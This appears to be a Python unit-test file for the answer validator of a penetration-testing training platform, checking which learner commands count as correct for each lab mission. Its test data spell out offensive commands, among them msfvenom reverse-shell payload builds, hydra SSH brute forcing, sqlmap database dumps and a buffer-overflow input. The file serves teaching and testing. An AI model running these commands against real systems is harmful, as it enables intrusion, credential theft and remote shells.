#!/usr/bin/env python3
"""Tests de core/validate.py, sans Docker : python3 -m unittest tests.test_validate"""
import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.labs import LABS
from core.registry import get_mission_by_id
from core.validate import is_valid_answer


def ok(mid, command):
    return is_valid_answer(command, get_mission_by_id(mid))


class OptionPlacement(unittest.TestCase):
    def test_other_options_before_the_expected_one(self):
        self.assertTrue(ok("nmap_15", "nmap -A -oN scan.txt 10.10.10.5"))
        self.assertTrue(ok("nmap_16", "nmap -sV -iL targets.txt"))
        self.assertTrue(ok("pass_06", "hashcat -m 0 -a 3 hash.txt ?l?l?l?l?d?d?d?d"))
        self.assertTrue(ok("txt_02", "grep -i -r password /etc/"))

    def test_option_of_another_command_does_not_count(self):
        self.assertFalse(ok("nmap_15", "nmap 10.10.10.5 | grep -oN x"))
        self.assertFalse(ok("nmap_15", "nmap 10.10.10.5; echo -oN"))

    def test_options_are_case_sensitive(self):
        self.assertFalse(ok("nmap_10", "nmap -sN 10.10.10.0/24"))
        self.assertFalse(ok("nmap_05", "nmap -oN scan.txt 10.10.10.5"))
        self.assertFalse(ok("nmap_15", "nmap -O 10.10.10.5"))
        self.assertFalse(ok("txt_06", "grep -e root /etc/passwd"))

    def test_words_other_than_options_ignore_case(self):
        self.assertTrue(ok("expl_03", "set rhosts 10.10.10.5"))
        self.assertTrue(ok("nmap_10", "NMAP -sn 10.10.10.0/24"))


class GenericKeywords(unittest.TestCase):
    """Un mot-clé seul (`linux`, `-l`, `--dump`...) ne doit pas valider la commande d'un autre outil."""

    def test_another_tool_with_the_same_option_is_refused(self):
        for mid, command in [
            ("watk_01", "ls --dbs"),
            ("watk_02", "mysqldump --tables"),
            ("watk_03", "tcpdump --dump"),
            ("pass_10", "ls -la"),
            ("pass_10", "ssh admin@10.10.10.5"),
            ("wrecon_04", "FUZZ"),
            ("expl_05", "uname -a linux"),
            ("expl_06", "cd windows"),
            ("expl_07", "php -v"),
            ("nmap_13", "echo --script vuln"),
            ("nav_04", "du -lh"),
            ("pwn_02", "nmap --script vuln 10.10.10.5"),
        ]:
            with self.subTest(mid=mid, command=command):
                self.assertFalse(ok(mid, command))

    def test_the_real_commands_are_still_accepted(self):
        for mid, command in [
            ("watk_01", "sqlmap -u 'http://target.com/page?id=1' --dbs"),
            ("watk_02", "sqlmap -u 'URL' -D database --tables"),
            ("watk_03", "sqlmap -u 'URL' -D db -T table --dump"),
            ("pass_10", "hydra -l admin -P rockyou.txt ssh://10.10.10.5"),
            ("wrecon_04", "ffuf -u 'http://target.com/page?FUZZ=test' -w params.txt"),
            ("expl_05", "msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf > shell.elf"),
            ("expl_06", "msfvenom -p windows/meterpreter/reverse_tcp LHOST=ip LPORT=4444 -f exe > shell.exe"),
            ("expl_07", "msfvenom -p php/reverse_php LHOST=ip LPORT=4444 -f raw > shell.php"),
            ("nmap_13", "nmap -sV --script=vuln 10.10.10.5"),
            ("nav_04", "ls -hl"),
            ("pwn_02", "python3 -c \"print('A'*72)\" | ./vuln"),
            ("pwn_02", "python3 -c \"print('A'*72)\" | ./pwn/vuln"),
        ]:
            with self.subTest(mid=mid, command=command):
                self.assertTrue(ok(mid, command))


class Solutions(unittest.TestCase):
    def test_every_lab_solution_is_accepted(self):
        for mid, spec in LABS.items():
            with self.subTest(mid=mid):
                self.assertTrue(ok(mid, spec["solution"]))

    def test_unrelated_command_is_refused(self):
        for mid in LABS:
            with self.subTest(mid=mid):
                self.assertFalse(ok(mid, "echo rien"))


if __name__ == "__main__":
    unittest.main()
